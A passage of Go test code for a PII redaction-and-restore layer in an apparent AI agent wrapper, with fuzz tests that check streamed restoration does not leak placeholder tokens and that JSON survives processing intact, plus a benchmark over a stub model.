	f.Add("see EMAIL_zq", "77 or email\\_ZQabc", uint8(2))
	f.Add("PHONE_zqaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", "TEXT_z", uint8(1))
	leak := regexp.MustCompile(`(?i)(EMAIL|PHONE|CARD|SSN|IBAN|IPADDR|ADDRESS|SECRET|PERSON|PRIVATE|TEXT)\\{0,2}_zq`)
	f.Fuzz(func(t *testing.T, a, b string, step uint8) {
		s := newSession(t)
		tok := redact(t, s, "maria@mail.test")
		text := a + tok + b
		r := s.restorer(modeText, RestoreArgs)
		var out strings.Builder
		for rest := text; rest != ""; {
			n := min(int(step)%9+1, len(rest))
			out.WriteString(r.push(rest[:n]))
			rest = rest[n:]
		}
		out.WriteString(r.flush())
		if leak.MatchString(out.String()) {
			t.Fatalf("%q shows %q", text, out.String())
		}
		if out.String() != s.Restore(text) {
			t.Fatalf("pieces %q, whole %q", out.String(), s.Restore(text))
		}
	})
}

func FuzzJSONKeepsItsBytes(f *testing.F) {
	f.Add(`{"a":[1,2.50,true,null,"\u00e9\n"],"b":{"c":"x@y.test"}}`)
	f.Fuzz(func(t *testing.T, src string) {
		n, err := parseJSON(src)
		if err != nil {
			return
		}
		var a, b any
		if json.Unmarshal([]byte(src), &a) != nil {
			return // A number too big for Go.
		}
		if json.Unmarshal([]byte(n.String()), &b) != nil || fmt.Sprint(a) != fmt.Sprint(b) {
			t.Fatalf("%q became %q", src, n.String())
		}
		s := newSession(t)
		if err := s.learnAny(context.Background(), src); err != nil {
			t.Fatal(err)
		}
		if out := s.replaceAny(src); embedded(src) != nil && !json.Valid([]byte(out)) {
			t.Fatalf("%q became %q", src, out)
		}
	})
}

func BenchmarkRequest(b *testing.B) {
	para := "The meeting on 2026-12-27 covered 14 items, see https://docs.test/a/b?c=1 for more. Ask maria@mail.test or +1 415 555 0123. "
	history := make([]afagent.Message, 40)
	for i := range history {
		history[i] = afagent.Message{Role: afagent.User, Content: strings.Repeat(para, 80) + fmt.Sprint(i)}
	}
	m := afagent.ModelFunc(func(context.Context, afagent.Request) (afagent.Response, error) { return afagent.Response{}, nil })
	b.SetBytes(int64(len(para) * 80 * 40))
	for b.Loop() {
		if _, err := newSession(b).Wrap(m).Complete(context.Background(), afagent.Request{Messages: history}); err != nil {
			b.Fatal(err)
		}
	}
}
